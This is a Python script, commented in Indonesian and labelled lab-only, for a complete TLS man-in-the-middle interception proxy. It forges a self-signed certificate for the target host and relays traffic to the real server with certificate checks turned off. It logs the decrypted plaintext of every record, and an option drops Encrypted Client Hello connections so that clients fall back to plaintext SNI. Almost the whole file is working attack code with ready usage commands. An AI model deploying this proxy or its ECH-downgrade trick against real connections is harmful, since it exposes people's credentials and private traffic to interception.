#!/usr/bin/env python3
"""
mitm_proxy.py -- TLS interception proxy (MITM lewat sertifikat), lab only.

Asumsi: server tujuan **TLS-secure** (TLS 1.2/1.3, cipher modern).
Tidak ada downgrade, tidak ada protokol lemah. Yang dieksploitasi murni
kepercayaan klien terhadap sertifikat.

    klien  <--TLS (cert proxy)-->  [proxy]  <--TLS normal-->  server

Kedua kaki memakai TLS modern. Plaintext hanya ada di dalam proxy, karena proxy
adalah UJUNG dari kedua sesi dan memegang kuncinya. Di kabel tetap ciphertext
(buktikan dengan tcp_tap.py).

Syarat mutlak: klien harus mempercayai sertifikat proxy.
  * CA terpasang di trust store -> tanpa peringatan sama sekali
  * self-signed (default di sini) -> browser minta klik "Proceed"

Mode:
  --listen 127.0.0.1:8080                  proxy eksplisit (klien kirim CONNECT)
  --listen 127.0.0.1:8443 --target H:443   akses langsung (TLS ke port proxy)

Pakai:
  python3 mitm_proxy.py --listen 127.0.0.1:8080 --target target.com:443
  curl -k https://127.0.0.1:8080/                        # mode langsung
  curl -sk -x http://127.0.0.1:8080 https://target.com/   # mode proxy
"""
import argparse
import os
import socket
import ssl
import subprocess
import sys
import threading
import time

LOG_PATH = "mitm_evidence.log"
_lock = threading.Lock()
_VER = {"TLSv1": "TLS1.0", "TLSv1.1": "TLS1.1", "TLSv1.2": "TLS1.2",
        "TLSv1.3": "TLS1.3"}


def log(msg):
    line = f"[{time.strftime('%H:%M:%S')}] {msg}"
    with _lock:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    print(line, flush=True)


def make_cert(cert="proxy.crt", key="proxy.key", host="192.168.1.14",
              extra_san=None):
    if os.path.exists(cert) and os.path.exists(key):
        log(f"[*] pakai sertifikat yang ada: {cert}")
        return
    sans = []
    if host:
        sans.append(f"IP:{host}" if host[0].isdigit() else f"DNS:{host}")
    for s in (extra_san or []):
        s = (s or "").strip()
        if not s:
            continue
        sans.append(f"IP:{s}" if s[0].isdigit() else f"DNS:{s}")
    sans += ["IP:127.0.0.1", "DNS:localhost"]
    log(f"[*] membuat sertifikat self-signed untuk {host} -> {cert}")
    log(f"    SAN: {','.join(sans)}")
    subprocess.run(
        ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
         "-keyout", key, "-out", cert, "-days", "365",
         "-subj", f"/CN={host}",
         "-addext", f"subjectAltName={','.join(sans)}"],
        check=True, capture_output=True)


def client_hello_info(buf):
    """Ringkas ClientHello: versi, jumlah suite, SNI, ALPN."""
    if len(buf) < 9 or buf[0] != 0x16 or buf[5] != 0x01:
        return "bukan ClientHello"
    hs_len = int.from_bytes(buf[6:9], "big")
    b = buf[9:9 + hs_len]
    if len(b) < 38:
        return "ClientHello terpotong"
    sidlen = b[34]
    p = 35 + sidlen
    n = int.from_bytes(b[p:p + 2], "big")
    p += 2
    suites = n // 2
    p += n
    if p < len(b):
        p += 1 + b[p]
    exts = {}
    if p + 2 <= len(b):
        el = int.from_bytes(b[p:p + 2], "big")
        p += 2
        end = min(p + el, len(b))
        while p + 4 <= end:
            et = int.from_bytes(b[p:p + 2], "big")
            ln = int.from_bytes(b[p + 2:p + 4], "big")
            p += 4
            exts[et] = b[p:p + ln]
            p += ln
    sni = ""
    if 0x0000 in exts and len(exts[0x0000]) > 5:
        e = exts[0x0000]
        sni = e[5:5 + int.from_bytes(e[3:5], "big")].decode("latin-1", "replace")
    alpn = ""
    if 0x0010 in exts:
        alpn = "".join(chr(c) for c in exts[0x0010] if 32 <= c < 127)
    return (f"hello {b[0]:02x}{b[1]:02x}, {suites} suite, "
            f"ext {len(exts)}, sni={sni!r}, alpn={alpn!r}"
            + (", ECH=ya" if 0xfe0d in exts else ""))


def has_ech(buf):
    """True kalau ClientHello membawa ekstensi encrypted_client_hello (0xfe0d)."""
    if len(buf) < 9 or buf[0] != 0x16 or buf[5] != 0x01:
        return False
    hs_len = int.from_bytes(buf[6:9], "big")
    b = buf[9:9 + hs_len]
    if len(b) < 38:
        return False
    p = 35 + b[34]
    if p + 2 > len(b):
        return False
    p += 2 + int.from_bytes(b[p:p + 2], "big")
    if p < len(b):
        p += 1 + b[p]
    if p + 2 > len(b):
        return False
    el = int.from_bytes(b[p:p + 2], "big")
    p += 2
    end = min(p + el, len(b))
    while p + 4 <= end:
        et = int.from_bytes(b[p:p + 2], "big")
        ln = int.from_bytes(b[p + 2:p + 4], "big")
        if et == 0xfe0d:
            return True
        p += 4 + ln
    return False


def _addrs(host, port, family):
    """Daftar sockaddr untuk host, sesuai family (inet/inet6/auto)."""
    fam = {"inet": socket.AF_INET, "inet6": socket.AF_INET6}.get(
        family, socket.AF_UNSPEC)
    infos = socket.getaddrinfo(host, port, fam, socket.SOCK_STREAM)
    if not infos:
        raise OSError(f"tidak ada alamat untuk {host} (family={family})")
    return [i[4] for i in infos]


def upstream_connect(host, port, sni=None, timeout=10.0, family="auto"):
    """Koneksi TLS ke server tujuan. `family` menentukan IPv4/IPv6 upstream.

    auto  : coba semua alamat (IPv6 dulu bila tersedia), fallback ke berikutnya
    inet  : paksa IPv4 — dipakai di jaringan NAT64 (64:ff9b::/96)
    inet6 : paksa IPv6
    """
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    last = None
    for sockaddr in _addrs(host, port, family):
        try:
            raw = socket.create_connection(sockaddr, timeout=timeout)
            raw.settimeout(timeout)
            return ctx.wrap_socket(raw, server_hostname=sni or None)
        except OSError as ex:          # termasuk ssl.SSLError
            last = ex
            continue
    raise OSError(f"semua alamat {host} gagal: {last}")


def relay(client, upstream, cid, args):
    total = {"up": 0, "down": 0}

    def c2s():
        try:
            while True:
                data = client.recv(16384)
                if not data:
                    break
                total["up"] += len(data)
                log(f"[>] klien->server {len(data)} B: "
                    f"{data[:args.dump].decode('latin-1', 'replace')!r}")
                upstream.sendall(data)
        except (ssl.SSLError, OSError):
            pass
        finally:
            try:
                upstream.shutdown(socket.SHUT_WR)
            except OSError:
                pass

    threading.Thread(target=c2s, daemon=True).start()
    try:
        while True:
            data = upstream.recv(16384)
            if not data:
                break
            total["down"] += len(data)
            log(f"[<] server->klien {len(data)} B: "
                f"{data[:args.dump].decode('latin-1', 'replace')!r}")
            client.sendall(data)
    except (ssl.SSLError, OSError, socket.timeout):
        pass
    finally:
        log(f"[*] selesai {cid}: naik {total['up']} B, turun {total['down']} B")


def handle(client_sock, addr, args, connect_target=None):
    cid = f"{addr[0]}:{addr[1]}"
    host, port = connect_target or (args.target_host, args.target_port)

    try:
        peeked = client_sock.recv(2048, socket.MSG_PEEK)
    except OSError:
        client_sock.close()
        return

    # ECH: SNI di ClientHello cuma nama penutup -> klien akan menolak cert kita.
    # Opsi --reject-ech menutup handshake supaya klien mengulang tanpa ECH.
    if getattr(args, "reject_ech", False) and has_ech(peeked):
        log(f"[*] {cid} ClientHello ber-ECH -> ditolak, menunggu klien fallback ke SNI plaintext")
        try:
            client_sock.close()
        except OSError:
            pass
        return

    # kaki klien: kita yang berperan sebagai "server", pakai cert sendiri
    try:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(args.cert, args.key)
        ctx.minimum_version = ssl.TLSVersion.TLSv1_2
        ctx.maximum_version = ssl.TLSVersion.MAXIMUM_SUPPORTED
        client = ctx.wrap_socket(client_sock, server_side=True)
    except (ssl.SSLError, OSError) as ex:
        log(f"[!] {cid} handshake klien gagal: {ex}")
        log(f"    {client_hello_info(peeked)}")
        client_sock.close()
        return

    # kaki server: TLS normal, SNI = host tujuan
    sni = args.sni or (host if not host[0].isdigit() else None)
    try:
        upstream = upstream_connect(host, port, sni, args.timeout,
                                    args.upstream_family)
    except (ssl.SSLError, OSError) as ex:
        log(f"[!] gagal konek ke {host}:{port} (SNI {sni}): {ex}")
        client.close()
        return

    cv, cc = client.version(), client.cipher()[0]
    uv, uc = upstream.version(), upstream.cipher()[0]
    log("─" * 68)
    log(f"[+] MITM aktif: {cid} -> {host}:{port}")
    log(f"    klien  : {_VER.get(cv, cv)} / {cc}")
    log(f"    target : {_VER.get(uv, uv)} / {uc}   (SNI {sni})")
    log("    -> kedua kaki TLS modern; plaintext hanya ada di proxy ini")

    relay(client, upstream, cid, args)
    try:
        client.close()
        upstream.close()
    except OSError:
        pass


def dispatch(client_sock, addr, args):
    cid = f"{addr[0]}:{addr[1]}"
    try:
        head = client_sock.recv(1, socket.MSG_PEEK)
    except OSError:
        client_sock.close()
        return
    if not head:
        client_sock.close()
        return

    if head[0] == 0x16:                     # klien langsung bicara TLS
        handle(client_sock, addr, args)
        client_sock.close()
        return

    raw = client_sock.recv(4096)
    first = raw.split(b"\r\n", 1)[0].decode("latin-1", "replace")

    if raw.startswith(b"CONNECT "):         # proxy eksplisit
        try:
            hostport = first.split()[1]
        except IndexError:
            client_sock.close()
            return
        host, _, port = hostport.partition(":")
        log(f"[*] CONNECT {hostport} dari {cid}")
        client_sock.sendall(b"HTTP/1.1 200 Connection Established\r\n"
                            b"Proxy-Agent: mitm-lab\r\n\r\n")
        handle(client_sock, addr, args, connect_target=(host, int(port or 443)))
        client_sock.close()
        return

    log(f"[!] {cid} kirim HTTP polos: {first!r} -> 301 ke https")
    loc = f"https://{args.listen_host}:{args.listen_port}/"
    body = f'<h3>Gunakan HTTPS</h3><a href="{loc}">{loc}</a>'.encode()
    client_sock.sendall(
        b"HTTP/1.1 301 Moved Permanently\r\nLocation: " + loc.encode()
        + b"\r\nContent-Type: text/html\r\nContent-Length: "
        + str(len(body)).encode() + b"\r\nConnection: close\r\n\r\n" + body)
    client_sock.close()


def parse_listen(spec):
    """'[::]:8080' -> ('::', 8080); '0.0.0.0:8080' -> ('0.0.0.0', 8080)."""
    if spec.startswith("["):
        host, _, port = spec[1:].partition("]:")
        return host, int(port or 8080)
    host, sep, port = spec.rpartition(":")
    if not sep or not port.isdigit():
        return spec, 8080
    return host or "0.0.0.0", int(port)


def main():
    ap = argparse.ArgumentParser(description="TLS interception proxy (lab)")
    ap.add_argument("--listen", default="127.0.0.1:8080",
                    help="alamat listen; pakai [::]:8080 untuk dual-stack IPv6+IPv4")
    ap.add_argument("--target", default="192.168.1.14:443",
                    help="host:port tujuan untuk mode akses langsung")
    ap.add_argument("--sni", default="", help="SNI saat konek ke target")
    ap.add_argument("--upstream-family", default="auto",
                    choices=["auto", "inet", "inet6"],
                    help="keluarga alamat untuk konek ke target (inet=paksa IPv4, "
                         "berguna di jaringan NAT64)")
    ap.add_argument("--cert", default="proxy.crt")
    ap.add_argument("--key", default="proxy.key")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--dump", type=int, default=400,
                    help="byte plaintext yang ditampilkan per record")
    ap.add_argument("--make-cert", action="store_true")
    ap.add_argument("--san", default="",
                    help="SAN tambahan dipisah koma (mis. nama penutup ECH: cloudflare-ech.com)")
    ap.add_argument("--reject-ech", action="store_true",
                    help="tolak ClientHello ber-ECH supaya klien fallback ke SNI plaintext")
    args = ap.parse_args()

    th, _, tp = args.target.partition(":")
    args.target_host, args.target_port = th, int(tp or 443)
    args.listen_host, args.listen_port = parse_listen(args.listen)
    extra_san = [s for s in args.san.split(",") if s.strip()]

    if args.make_cert:
        make_cert(args.cert, args.key, args.target_host, extra_san)
        return 0
    make_cert(args.cert, args.key, args.target_host, extra_san)

    if args.listen_host in ("::", "::0", ""):
        # dual-stack: terima IPv6 dan IPv4 (IPv4-mapped) di satu socket
        srv = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            srv.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 0)
        except OSError:
            pass
        srv.bind(("::", args.listen_port))
        fam = "IPv6+IPv4 (dual-stack)"
    else:
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((args.listen_host, args.listen_port))
        fam = "IPv4"
    srv.listen(32)
    log(f"[*] listen {args.listen_host}:{args.listen_port}  [{fam}]  "
        f"target {args.target_host}:{args.target_port} "
        f"(upstream {args.upstream_family})")
    log("[*] Ctrl+C untuk berhenti")
    try:
        while True:
            cs, addr = srv.accept()
            threading.Thread(target=dispatch, args=(cs, addr, args),
                             daemon=True).start()
    except KeyboardInterrupt:
        log("[*] berhenti")
    finally:
        srv.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
